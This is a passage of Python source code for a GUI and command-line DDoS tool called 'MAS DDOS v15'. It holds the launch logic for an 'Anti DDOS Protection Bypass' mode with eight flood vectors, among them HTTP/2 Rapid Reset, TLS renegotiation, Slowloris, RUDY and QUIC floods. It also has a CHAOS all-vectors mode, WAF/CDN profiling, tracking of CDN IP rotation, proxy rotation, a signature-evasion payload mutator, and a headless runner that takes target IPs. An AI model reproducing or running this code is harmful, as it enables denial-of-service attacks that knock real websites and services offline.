                tracker=DomainTracker(domain,port=port,interval=60.0)
                stop_dummy=threading.Event()
                profile=_bypass_server_profiler(tracker,port,stop_dummy)
                tracker.stop()
                stack=", ".join(set(profile.get("stack",[]))) or "unknown"
                waf=", ".join(set(profile.get("waf",[]))) or "none detected"
                ports=profile.get("open_ports",[])
                ms=profile.get("avg_ms",0)
                ips=profile.get("ips",[])
                tls="YES" if profile.get("tls") else "NO"
                result=(f"[PROFILER] {domain} | IPs: {ips} | open ports: {ports} | "
                        f"stack: {stack} | WAF/CDN: {waf} | TLS: {tls} | resp: {ms}ms")
                col=RED_BRIGHT if "cloudflare" in waf.lower() or "akamai" in waf.lower() else CYAN
                self.root.after(0,lambda:(
                    self._profiler_lbl.config(text=result,fg=col),
                    self._ll(result,"c"),
                    self._bypass_ip_lbl.config(text=" | ".join(ips[:4])),
                    self._byp_ips_lbl.config(text=" | ".join(ips[:3]))))
            except Exception as e:
                self.root.after(0,lambda:self._profiler_lbl.config(text=f"[PROFILER] error: {e}",fg=RED_BRIGHT))
            finally:
                self.root.after(0,lambda:self._bypass_profile_btn.config(state="normal"))
        threading.Thread(target=_run,daemon=True).start()

    def _launch_bypass_domain(self):
        if self._bypass_running: return
        domain=self._bypass_domain_var.get().strip()
        if not domain: self._ll("[BYPASS] no domain","r2"); return
        vectors=[k for k,v in self._bypass_vec_vars.items() if v.get()]
        if not vectors: self._ll("[BYPASS] no vectors selected","r2"); return
        try:
            port=int(self._bypass_port_var.get())
            thr=max(1,int(self._bypass_thr_var.get()))
            interval=max(1.0,float(self._bypass_int_var.get()))
        except Exception as e: self._ll(f"[BYPASS] bad input: {e}","r2"); return
        ramp=self._bypass_ramp_var.get()
        self._start_bypass_session(domain,port,vectors,thr,interval,ramp)

    def _launch_chaos_instant(self):
        """CHAOS mode — all 18 vectors, max threads, instant."""
        domain=self._bypass_domain_var.get().strip()
        if not domain: self._ll("[BYPASS] enter domain first","r2"); return
        try: port=int(self._bypass_port_var.get())
        except: port=443
        [v.set(True) for v in self._bypass_vec_vars.values()]
        cores=os.cpu_count() or 4
        thr=max(6,cores*3)
        self._start_bypass_session(domain,port,list(self._bypass_vec_vars.keys()),thr,5.0,False)

    def _start_bypass_session(self,domain,port,vectors,thr,interval,ramp=False):
        if self._bypass_running: return
        self._bypass_running=True; self._bypass_stop_ev=threading.Event()
        self._bypass_launch_btn.config(state="disabled")
        self._bypass_chaos_btn.config(state="disabled")
        self._bypass_stop_btn.config(state="normal",bg=RED,fg=WHITE)
        self._bypass_status_lbl.config(
            text=f"FIRING → {domain}:{port} | {len(vectors)} vectors | {thr}T each | {'RAMP' if ramp else 'FULL'} mode",
            fg=PINK)
        self._byp_domain_lbl.config(text=domain)
        self._byp_vectors_lbl.config(text=str(len(vectors)))
        self._byp_health_lbl.config(text="CHECKING...",fg=YELLOW)
        self._ll(f"[BYPASS] → {domain}:{port} | vectors: {len(vectors)} | {thr}T each | {'RAMP' if ramp else 'INSTANT'}","pk")

        # health monitor thread
        def _health_monitor():
            while not self._bypass_stop_ev.wait(5.0):
                try:
                    t0=time.monotonic()
                    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
                    s.settimeout(3.0)
                    try:
                        tracker=self._bypass_tracker
                        ip=tracker.ip() if tracker else socket.gethostbyname(domain)
                    except: ip=domain
                    err=s.connect_ex((ip,port))
                    ms=int((time.monotonic()-t0)*1000)
                    s.close()
                    if err==0:
                        col=GREEN_BRIGHT if ms<200 else YELLOW if ms<800 else RED_BRIGHT
                        status=f"UP  {ms}ms"
                    else:
                        col=RED_BRIGHT; status=f"DOWN (err {err})"
                    self.root.after(0,lambda c=col,st=status:(
                        self._byp_health_lbl.config(text=st,fg=c),
                        self._health_ping_lbl.config(text=f"health: {st}",fg=c)))
                except Exception:
                    self.root.after(0,lambda:self._byp_health_lbl.config(text="ERR",fg=RED_BRIGHT))
        threading.Thread(target=_health_monitor,daemon=True).start()

        def on_tick(elapsed,alive):
            self.root.after(0,lambda:(
                self._byp_elapsed_lbl.config(text=f"{elapsed:.0f}s"),
                self._byp_threads_lbl.config(text=str(alive))))

        def on_done():
            self.root.after(0,self._fin_bypass)

        def _ramp_launch():
            # start with 25% threads, ramp to 100% over 30s
            if ramp:
                ramp_thr=max(1,thr//4)
                self._ll(f"[BYPASS] RAMP mode — starting at {ramp_thr}T/vec → escalating to {thr}T/vec over 30s","y")
                run_bypass_domain_session(domain,port,vectors,ramp_thr,
                                          self._bypass_stop_ev,
                                          on_tick=on_tick,on_done=None,
                                          resolve_interval=interval)
                if not self._bypass_stop_ev.is_set():
                    ramp_thr=max(1,thr//2)
                    self._ll(f"[BYPASS] RAMP 50% → {ramp_thr}T/vec","y")
            # full launch
            run_bypass_domain_session(domain,port,vectors,thr,
                                      self._bypass_stop_ev,
                                      on_tick=on_tick,on_done=on_done,
                                      resolve_interval=interval)

        threading.Thread(target=_ramp_launch,daemon=True).start()

    def _stop_bypass(self):
        self._bypass_stop_ev.set()

    def _fin_bypass(self):
        self._bypass_running=False
        self._bypass_launch_btn.config(state="normal")
        self._bypass_chaos_btn.config(state="normal")
        self._bypass_stop_btn.config(state="disabled",bg="#3a1500",fg="#888")
        self._bypass_status_lbl.config(text="DONE — server survived or fell silent",fg=YELLOW)
        self._byp_elapsed_lbl.config(text="—")
        self._byp_threads_lbl.config(text="—")
        self._byp_health_lbl.config(text="IDLE",fg=GREY_HI)

    # ── health ping display attr (safe init) ──────────────────────────────────
    _bypass_ip_lbl=None

    def _stop_(self): _request_stop()

    # ── update/done ───────────────────────────────────────────────────────────
    def _upd(self,el,sent,drop,pps,mbps,avg_lat,bots):
        self.ss.config(text=f"{sent:,}"); self.sd.config(text=f"{drop:,}")
        self.sp2.config(text=f"{pps:,.0f}"); self.sm.config(text=f"{mbps:.3f}")
        self.se.config(text=f"{el:.1f}s"); self.slat.config(text=f"{avg_lat:.1f}ms" if avg_lat>0 else "—")
        self.sbots.config(text=str(bots)); self._bots_bar.config(text=f"BOTS/PROCS: {bots}")

    def _done_mp(self):    self.root.after(0,self._fin_mp)
    def _done_int(self):   self.root.after(0,self._fin_int)
    def _done_domain(self):self.root.after(0,self._fin_domain)
    def _done_else(self):  self.root.after(0,self._fin_else)
    def _done_ip(self):    self.root.after(0,self._fin_ip)

    def _fin_mp(self):
        self.running=False; self._set_mp_running(False)
        self.sst.config(text="DONE",fg=YELLOW); self._gov_bar.config(text="GOV: OFF",fg=GREY_HI)
        self._pulse()
    def _fin_int(self):
        self.running=False; self._set_intensity_running(False)
        self._int_status.config(text="DONE",fg=YELLOW)
    def _fin_domain(self):
        self.running=False
        self.b_dom.config(state="normal")
        self.b_dom_stop.config(state="disabled",bg="#3a1500",fg="#888")
        self._dom_status.config(text="DONE",fg=YELLOW)
    def _fin_else(self):
        self.running=False; self._set_else_running(False)
        self._else_status.config(text="DONE",fg=YELLOW)
        self._else_bots_lbl.config(text="PROCS: 0")
    def _fin_ip(self):
        self.running=False
        self.b_ddos.config(state="normal")
        self.b_ddos_stop.config(state="disabled",bg="#3a1500",fg="#888")
        self._ddos_status.config(text="DONE",fg=YELLOW)

    def _set_mp_running(self,v):
        en="disabled" if v else "normal"
        for b in self._mp_btns:
            try: b.config(state=en)
            except: pass
        self.bsp.config(state="normal" if v else "disabled",
                        bg=RED if v else "#3a1500",fg=WHITE if v else "#888")
    def _set_intensity_running(self,v):
        en="disabled" if v else "normal"
        for b in self._int_btns:
            try: b.config(state=en)
            except: pass
        self.bsp_int.config(state="normal" if v else "disabled",
                            bg=RED if v else "#3a1500",fg=WHITE if v else "#888")
    def _set_else_running(self,v):
        self.be_launch.config(state="disabled" if v else "normal")
        self.be_stop.config(state="normal" if v else "disabled",
                            bg=RED if v else "#3a1500",fg=WHITE if v else "#888")

    def _pulse(self):
        if self.running: return
        self._pulse_p=not self._pulse_p
        try:
            col=ORANGE if self._pulse_p else ORANGE_DIM
            self.bmx.config(bg=col if self._pulse_p else RED_DIM,
                            fg=WHITE if self._pulse_p else "#ff4444")
        except: pass
        self.root.after(700,self._pulse)

    def _clr(self):
        self.log.config(state="normal"); self.log.delete("1.0","end"); self.log.config(state="disabled")

    def _ll(self,msg,tag="c"):
        M={WHITE:"w",GREEN:"g",GREEN_BRIGHT:"g2",RED:"r",RED_BRIGHT:"r2",
           ORANGE:"o",ORANGE_HI:"o2",CYAN:"c",GREY_HI:"gr",YELLOW:"y",PURPLE:"p",
           MC_GREEN:"mc",BLUE:"b",NUKE_COL:"nk",BENCH_COL:"fb",TLS_COL:"tl",
           DNS_COL:"dn",SLOW_COL:"sl",ICMP_COL:"ic",ULTRA_COL:"um",ULTRAPLUS_COL:"up",
           MODE_COL:"md",AMBER:"am",PINK:"pk",GOLD:"gd",PROXY_ON:"px",PROXY_LIVE:"pxl",
           PROXY_DEAD:"pxd",PROXY_TEST:"pxt"}
        t=M.get(tag,tag) if isinstance(tag,str) else "c"
        self.log.config(state="normal"); self.log.insert("end",msg+"\n",t)
        self.log.see("end"); self.log.config(state="disabled")

    def _poll(self):
        M={WHITE:"w",GREEN:"g",GREEN_BRIGHT:"g2",RED:"r",RED_BRIGHT:"r2",
           ORANGE:"o",ORANGE_HI:"o2",CYAN:"c",GREY_HI:"gr",YELLOW:"y",PURPLE:"p",
           MC_GREEN:"mc",BLUE:"b",NUKE_COL:"nk",BENCH_COL:"fb",TLS_COL:"tl",
           DNS_COL:"dn",SLOW_COL:"sl",ICMP_COL:"ic",ULTRA_COL:"um",ULTRAPLUS_COL:"up",
           MODE_COL:"md",AMBER:"am",PINK:"pk",GOLD:"gd",PROXY_ON:"px",PROXY_LIVE:"pxl",
           PROXY_DEAD:"pxd",PROXY_TEST:"pxt"}
        try:
            while True:
                msg,col=_log_queue.get_nowait(); self._ll(msg,M.get(col,"c"))
        except queue.Empty: pass
        self.root.after(50,self._poll)

    def _sys_poll(self):
        b=_bots()
        self._bots_bar.config(text=f"BOTS/PROCS: {b}")
        try: self._else_bots_lbl.config(text=f"PROCS: {b}")
        except: pass
        self.root.after(1000,self._sys_poll)



# ══════════════════════════════════════════════════════════════════════════════
#  ENTRY POINT
# ══════════════════════════════════════════════════════════════════════════════
    # ══════════════════════════════════════════════════════════════════════════
    #  ANTI DDOS PROTECTION TAB  (v12 new)
    # ══════════════════════════════════════════════════════════════════════════
    def _build_anti_bypass_tab(self):
        p=self.tab_bypass
        # header
        hdr=tk.Frame(p,bg=BG2,pady=10,padx=18); hdr.pack(fill="x")
        tk.Label(hdr,text="🛡 Anti DDOS Protection Bypass",bg=BG2,fg=PINK,
                 font=tkfont.Font(family="Consolas",size=14,weight="bold")).pack(side="left")
        tk.Label(hdr,text="  —  domain-aware L7 engine  |  follows CDN IP rotation live  |  8 bypass vectors",
                 bg=BG2,fg=GREY_HI,font=self.fl).pack(side="left")
        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")
        # target row
        tr=tk.Frame(p,bg=BG3,pady=10,padx=18); tr.pack(fill="x")
        def _lbl(txt): tk.Label(tr,text=txt,bg=BG3,fg=GREY_HI,font=self.fl).pack(side="left")
        def _ent(var,w): tk.Entry(tr,textvariable=var,bg=BG4,fg=WHITE,insertbackground=WHITE,relief="flat",bd=0,font=self.fm2,width=w).pack(side="left",padx=(4,12),ipady=4)
        self._bypass_domain_var=tk.StringVar(value=""); self._bypass_port_var=tk.StringVar(value="443")
        self._bypass_thr_var=tk.StringVar(value=str(max(4,(os.cpu_count() or 4)*2)))
        self._bypass_int_var=tk.StringVar(value="5")
        _lbl("DOMAIN")
        tk.Entry(tr,textvariable=self._bypass_domain_var,bg=BG4,fg=WHITE,insertbackground=WHITE,
                 relief="flat",bd=0,font=self.fm2,width=30).pack(side="left",padx=(4,16),ipady=4)
        _lbl("PORT");        _ent(self._bypass_port_var,6)
        _lbl("THREADS/VEC"); _ent(self._bypass_thr_var,5)
        _lbl("RESOLVE s");   _ent(self._bypass_int_var,4)
        self._bypass_ip_lbl=tk.Label(tr,text="IPs: —",bg=BG3,fg=CYAN,font=self.fm)
        self._bypass_ip_lbl.pack(side="left",padx=12)
        tk.Frame(p,bg=BORDER_HI,height=1).pack(fill="x")
        # vector checkboxes
        vc_hdr=tk.Frame(p,bg=BG,pady=6,padx=18); vc_hdr.pack(fill="x")
        tk.Label(vc_hdr,text="ATTACK VECTORS  (select any combination — CHAOS = all 8)",
                 bg=BG,fg=ORANGE,font=self.ftag).pack(side="left")
        vc_row=tk.Frame(p,bg=BG,padx=18,pady=4); vc_row.pack(fill="x")
        _VEC_INFO=[
            ("http_flood",    "HTTP/1.1 Cache-Bust Flood",   CYAN),
            ("tls_flood",     "HTTPS TLS Handshake Flood",   BLUE),
            ("h2_rapid_reset","HTTP/2 Rapid Reset CVE-44487",PURPLE),
            ("tls_reneg",     "TLS Renegotiation Exhaust",   PINK),
            ("http_pipeline", "HTTP Pipeline 256-req Burst", YELLOW),
            ("slowloris",     "Slowloris (real domain)",     ORANGE),
            ("rudy",          "RUDY Slow-POST body drip",    AMBER),
            ("quic_flood",    "QUIC UDP/443 Flood",          GREEN_BRIGHT),
        ]
        self._bypass_vec_vars={}
        for i,(key,label,col) in enumerate(_VEC_INFO):
            v=tk.BooleanVar(value=True); self._bypass_vec_vars[key]=v
            tk.Checkbutton(vc_row,text=f"  {label}",variable=v,bg=BG4,fg=col,selectcolor=BG3,
                           activebackground=BG4,activeforeground=WHITE,font=self.fl,
                           relief="flat",bd=0,padx=8,pady=4,cursor="hand2").grid(
                           row=i//4,column=i%4,padx=4,pady=2,sticky="w")
        # quick-select buttons
        sel_row=tk.Frame(p,bg=BG,padx=18,pady=4); sel_row.pack(fill="x")
        bkw=dict(relief="flat",bd=0,font=self.fl,padx=8,pady=3,cursor="hand2")
        tk.Button(sel_row,text="✅ ALL",bg=BG3,fg=GREEN_BRIGHT,
                  command=lambda:[v.set(True) for v in self._bypass_vec_vars.values()],**bkw).pack(side="left",padx=(0,4))
        tk.Button(sel_row,text="⬛ NONE",bg=BG3,fg=GREY_HI,
                  command=lambda:[v.set(False) for v in self._bypass_vec_vars.values()],**bkw).pack(side="left",padx=(0,4))
        tk.Button(sel_row,text="🔥 CHAOS ALL",bg=NUKE_COL,fg=WHITE,font=self.fb,
                  padx=14,pady=3,cursor="hand2",relief="flat",bd=0,
                  command=lambda:[v.set(True) for v in self._bypass_vec_vars.values()]).pack(side="left",padx=(0,8))
        tk.Button(sel_row,text="🌐 HTTP ONLY",bg=BG3,fg=CYAN,
                  command=lambda:[self._bypass_vec_vars[k].set(k in("http_flood","http_pipeline","slowloris","rudy")) for k in self._bypass_vec_vars],**bkw).pack(side="left",padx=(0,4))
        tk.Button(sel_row,text="🔒 TLS ONLY",bg=BG3,fg=BLUE,
                  command=lambda:[self._bypass_vec_vars[k].set(k in("tls_flood","h2_rapid_reset","tls_reneg")) for k in self._bypass_vec_vars],**bkw).pack(side="left",padx=(0,4))
        tk.Button(sel_row,text="⚡ L7 CRUSH",bg=BG3,fg=PURPLE,
                  command=lambda:[self._bypass_vec_vars[k].set(k in("h2_rapid_reset","http_pipeline","slowloris","rudy","tls_reneg")) for k in self._bypass_vec_vars],**bkw).pack(side="left")
        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")
        # stats bar
        sb2=tk.Frame(p,bg=BG4,pady=8,padx=18); sb2.pack(fill="x")
        def _st(lbl,col,w=12):
            f=tk.Frame(sb2,bg=BG4); f.pack(side="left",padx=14)
            tk.Label(f,text=lbl,bg=BG4,fg=GREY_HI,font=self.fsc).pack()
            v=tk.Label(f,text="—",bg=BG4,fg=col,font=tkfont.Font(family="Consolas",size=16,weight="bold"),width=w,anchor="center")
            v.pack(); return v
        self._byp_elapsed_lbl=_st("ELAPSED",WHITE,8)
        self._byp_threads_lbl=_st("THREADS",CYAN,8)
        self._byp_vectors_lbl=_st("VECTORS",ORANGE,6)
        self._byp_domain_lbl =_st("DOMAIN",PINK,24)
        self._byp_ips_lbl    =_st("LIVE IPs",GREEN_BRIGHT,28)
        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")
        self._bypass_status_lbl=tk.Label(p,text="IDLE — select vectors and fire",
                                          bg=BG,fg=GREY_HI,font=self.ft2,pady=6)
        self._bypass_status_lbl.pack(fill="x",padx=18)
        # launch/stop
        bf=tk.Frame(p,bg=BG,pady=12,padx=18); bf.pack(fill="x")
        self._bypass_launch_btn=tk.Button(
            bf,text="🛡  LAUNCH BYPASS FLOOD",bg=PINK,fg=BG,
            font=tkfont.Font(family="Consolas",size=13,weight="bold"),
            relief="flat",bd=0,padx=24,pady=12,cursor="hand2",
            activebackground=RED_BRIGHT,activeforeground=WHITE,
            command=self._launch_bypass_domain)
        self._bypass_launch_btn.pack(side="left",padx=(0,10))
        self._bypass_stop_btn=tk.Button(
            bf,text="■  STOP",bg="#3a1500",fg="#888",font=self.fb,
            relief="flat",bd=0,padx=16,pady=12,cursor="hand2",
            activebackground=RED,activeforeground=WHITE,state="disabled",
            command=self._stop_bypass)
        self._bypass_stop_btn.pack(side="left")
        self._bypass_running=False; self._bypass_stop_ev=threading.Event()
        tk.Label(p,text="⚠  targets domain directly — follows CDN IP rotation — real SNI — cache-busting — no IP locking",
                 bg=BG,fg=GREY_HI,font=self.fsc,pady=4).pack(fill="x",padx=18)

    def _launch_bypass_domain(self):
        if self._bypass_running: return
        domain=self._bypass_domain_var.get().strip()
        if not domain: self._ll("[BYPASS] no domain","r2"); return
        vectors=[k for k,v in self._bypass_vec_vars.items() if v.get()]
        if not vectors: self._ll("[BYPASS] no vectors selected","r2"); return
        try:
            port=int(self._bypass_port_var.get())
            thr=max(1,int(self._bypass_thr_var.get()))
            interval=max(1.0,float(self._bypass_int_var.get()))
        except Exception as e: self._ll(f"[BYPASS] bad input: {e}","r2"); return
        self._bypass_running=True; self._bypass_stop_ev=threading.Event()
        self._bypass_launch_btn.config(state="disabled")
        self._bypass_stop_btn.config(state="normal",bg=RED,fg=WHITE)
        self._bypass_status_lbl.config(text=f"FIRING → {domain}:{port} | {len(vectors)} vectors | {thr}T each",fg=PINK)
        self._byp_domain_lbl.config(text=domain); self._byp_vectors_lbl.config(text=str(len(vectors)))
        self._ll(f"[BYPASS] → {domain}:{port} | vectors: {vectors}","pk")
        self._ll(f"[BYPASS] {thr}T/vec | {len(vectors)*thr} total threads | resolve every {interval:.0f}s | DomainTracker armed","c")
        def on_tick(elapsed,alive):
            self.root.after(0,lambda:(
                self._byp_elapsed_lbl.config(text=f"{elapsed:.0f}s"),
                self._byp_threads_lbl.config(text=str(alive))))
        def on_done(): self.root.after(0,self._fin_bypass)
        threading.Thread(target=run_bypass_domain_session,
            args=(domain,port,vectors,thr,self._bypass_stop_ev),
            kwargs={"on_tick":on_tick,"on_done":on_done,"resolve_interval":interval},
            daemon=True).start()

    def _stop_bypass(self): self._bypass_stop_ev.set()

    def _fin_bypass(self):
        self._bypass_running=False
        self._bypass_launch_btn.config(state="normal")
        self._bypass_stop_btn.config(state="disabled",bg="#3a1500",fg="#888")
        self._bypass_status_lbl.config(text="DONE",fg=YELLOW)
        self._byp_elapsed_lbl.config(text="—"); self._byp_threads_lbl.config(text="—")

    # ── v15: keyboard shortcuts ───────────────────────────────────────────────
    def _kb_start(self):
        """Ctrl+S — start current attack if not running."""
        try: self._launch()
        except: pass

    def _kb_stop(self):
        """Ctrl+X — stop current attack."""
        try: self._stop()
        except: pass

    def _kb_save_profile(self):
        """Ctrl+P — save current settings as a named profile."""
        from tkinter.simpledialog import askstring
        name=askstring("Save Profile","Profile name:",parent=self._root)
        if not name: return
        try:
            cfg={
                "target":  self._target_var.get(),
                "port":    self._port_var.get(),
                "mode":    self._mode_var.get(),
                "threads": self._threads_var.get(),
                "duration":self._dur_var.get(),
            }
            _profile_save_current(name,cfg)
            messagebox.showinfo("Profile Saved",f"Profile '{name}' saved.",parent=self._root)
        except Exception as e:
            messagebox.showerror("Error",str(e),parent=self._root)

    def _kb_load_profile(self):
        """Ctrl+L — load a named profile."""
        from tkinter.simpledialog import askstring
        profiles=_profiles_load()
        if not profiles:
            messagebox.showinfo("Profiles","No saved profiles found.",parent=self._root); return
        names=", ".join(profiles.keys())
        name=askstring("Load Profile",f"Available: {names}\nEnter name:",parent=self._root)
        if not name: return
        cfg=_profile_load_named(name)
        if not cfg:
            messagebox.showerror("Error",f"Profile '{name}' not found.",parent=self._root); return
        try:
            self._target_var.set(cfg.get("target",""))
            self._port_var.set(cfg.get("port",80))
            self._mode_var.set(cfg.get("mode","syn"))
            self._threads_var.set(cfg.get("threads",4))
            self._dur_var.set(cfg.get("duration",60))
            _log(f"[PROFILES] Loaded profile '{name}'",ACID_GREEN)
        except Exception as e:
            messagebox.showerror("Error",str(e),parent=self._root)

    def _kb_toggle_mutate(self):
        """Ctrl+M — toggle payload mutator on/off."""
        global MUTATE_ENABLED
        MUTATE_ENABLED = not MUTATE_ENABLED
        state="ON" if MUTATE_ENABLED else "OFF"
        _log(f"[MUTATOR] Payload mutator {state}",ACID_GREEN if MUTATE_ENABLED else YELLOW)


# ══════════════════════════════════════════════════════════════════════════════
#  CONFIG PROFILES  (v15)
# ══════════════════════════════════════════════════════════════════════════════
_PROFILES_PATH = os.path.join(os.path.expanduser("~"), ".mas_ddos_profiles.json")

def _profiles_load()->dict:
    try:
        with open(_PROFILES_PATH,"r") as f: return json.load(f)
    except: return {}

def _profiles_save(profiles:dict):
    try:
        with open(_PROFILES_PATH,"w") as f: json.dump(profiles,f,indent=2)
    except Exception as e: _log(f"[PROFILES] Save failed: {e}",YELLOW)

def _profile_save_current(name:str, cfg:dict):
    p=_profiles_load(); p[name]=cfg; _profiles_save(p)
    _log(f"[PROFILES] Saved profile '{name}'",ACID_GREEN)

def _profile_load_named(name:str)->dict|None:
    p=_profiles_load(); return p.get(name)

# ══════════════════════════════════════════════════════════════════════════════
#  CLI  (v15 — headless mode)
# ══════════════════════════════════════════════════════════════════════════════
def _cli_run(args):
    """Headless CLI attack runner — no GUI required."""
    global MULTI_TARGETS, MUTATE_ENABLED, _MC_UNLIMITED
    targets = [t.strip() for t in args.targets.split(",") if t.strip()]
    if not targets:
        print("[CLI] No valid targets."); return
    MULTI_TARGETS = targets
    if args.mutate: MUTATE_ENABLED = True
    if args.unlimited_names: _MC_UNLIMITED = True
    duration = args.duration
    port = args.port
    mode = args.mode
    threads = args.threads
    print(f"[MAS v15 CLI] Targets: {targets} | Mode: {mode} | Port: {port} | Threads: {threads} | Duration: {duration}s")
    stop_ev = multiprocessing.Event()
    mp_sent   = multiprocessing.Value("Q",0); mp_bytes  = multiprocessing.Value("Q",0)
    mp_drop   = multiprocessing.Value("Q",0); mp_ls     = multiprocessing.Value("d",0.0)
    mp_lc     = multiprocessing.Value("Q",0); mp_lmin   = multiprocessing.Value("d",9e9)
    mp_lmax   = multiprocessing.Value("d",0.0)
    mp_args   = (mp_sent,mp_bytes,mp_drop,mp_ls,mp_lc,mp_lmin,mp_lmax)
    governors = []
    for target in targets:
        modes = _COMBOS.get(mode,[mode]) if mode in _COMBOS else [mode]
        modes = [m for m in modes if m in _WORKER_MAP]
        if not modes: print(f"[CLI] Unknown mode: {mode}"); continue
        gov = Governor(modes,target,port,threads,{},stop_ev,mp_args,
                       cpu_target=GOV_CPU_TARGET,interval=GOV_INTERVAL)
        gov.start(); governors.append(gov)
        # spawn initial procs
        for _ in range(max(1,threads//4)): gov._spawn()
    start=time.time()
    try:
        while time.time()-start < duration:
            elapsed=time.time()-start
            sent=mp_sent.value; byt=mp_bytes.value
            pps=sent/max(elapsed,1); mbps=byt*8/max(elapsed,1)/1e6
            print(f"\r[{elapsed:.0f}s/{duration}s] PPS:{pps:.0f} Mbps:{mbps:.2f} Sent:{sent} Drop:{mp_drop.value}  ",end="",flush=True)
            time.sleep(1.0)
    except KeyboardInterrupt: print("\n[CLI] Interrupted")
    finally:
        stop_ev.set()
        for gov in governors: gov.stop()
        print(f"\n[CLI] Done. Total sent: {mp_sent.value:,} pkts, {mp_bytes.value/1e9:.3f} GB")

def main():
    # ── CLI detection ─────────────────────────────────────────────────────────
    if len(sys.argv)>1:
        p=argparse.ArgumentParser(description="MAS DDOS v15 — CLI mode")
        p.add_argument("-t","--targets",required=True,help="Target IP(s), comma-separated")
        p.add_argument("-m","--mode",default="syn",help="Attack mode (e.g. syn, udp, blitz2, stealth, max_v15)")
        p.add_argument("-P","--port",type=int,default=80,help="Target port")
        p.add_argument("-T","--threads",type=int,default=4,help="Threads per process")
        p.add_argument("-d","--duration",type=float,default=60.0,help="Duration in seconds")
        p.add_argument("--mutate",action="store_true",help="Enable payload mutator (sig evasion)")
        p.add_argument("--unlimited-names",action="store_true",help="Unlimited MC name generation")
        p.add_argument("--list-modes",action="store_true",help="Print all available modes and exit")
        args=p.parse_args()
        if args.list_modes:
            print("TCP:",_TCP_MODES)
            print("UDP:",_UDP_MODES)
            print("ICMP:",_ICMP_MODES)
            print("AMP:",_AMP_MODES)
            print("L7:",_L7_MODES)
            print("MC:",_MC_MODES)
            print("COMBO:",_COMBO_MODES)
            return
        _cli_run(args)
        return
    # ── GUI mode ─────────────────────────────────────────────────────────────
    if USE_DISCORD_BOT:
        threading.Thread(target=_start_discord_bot,daemon=True).start()
    # auto-load proxy.txt from same dir if exists
    here=os.path.dirname(os.path.abspath(__file__))
    auto_proxy=os.path.join(here,"proxy.txt")
    if os.path.exists(auto_proxy):
        PROXY_MGR.load(auto_proxy)
        PROXY_MGR.start_checker(interval=60.0)
    root=tk.Tk(); app=App(root)
    # bind keyboard shortcuts (v15)
    root.bind("<Control-s>",lambda e:app._kb_start())
    root.bind("<Control-x>",lambda e:app._kb_stop())
    root.bind("<Control-p>",lambda e:app._kb_save_profile())
    root.bind("<Control-l>",lambda e:app._kb_load_profile())
    root.bind("<Control-m>",lambda e:app._kb_toggle_mutate())
    # if proxies auto-loaded, build rows after mainloop starts
    if PROXY_MGR.proxies():
        root.after(200,app._proxy_build_rows)
    root.protocol("WM_DELETE_WINDOW",lambda:(root.destroy(),os._exit(0)))
    root.mainloop()

if __name__=="__main__":
    multiprocessing.freeze_support()
    # on windows spawn is already default — don't force it, causes issues
    import traceback, os as _os
    _logfile = _os.path.join(_os.path.dirname(_os.path.abspath(__file__)), "mas_crash.log")
    try:
        main()
    except Exception as _e:
        with open(_logfile, "w") as _f:
            _f.write("MAS DDOS v15 CRASH REPORT\n")
            _f.write("="*50+"\n")
            traceback.print_exc(file=_f)
        # try show messagebox too
        try:
            import tkinter.messagebox as _mb
            import tkinter as _tk
            _r=_tk.Tk(); _r.withdraw()
            _mb.showerror("MAS CRASH", f"Error:\n{_e}\n\nSee mas_crash.log")
            _r.destroy()
        except Exception:
            pass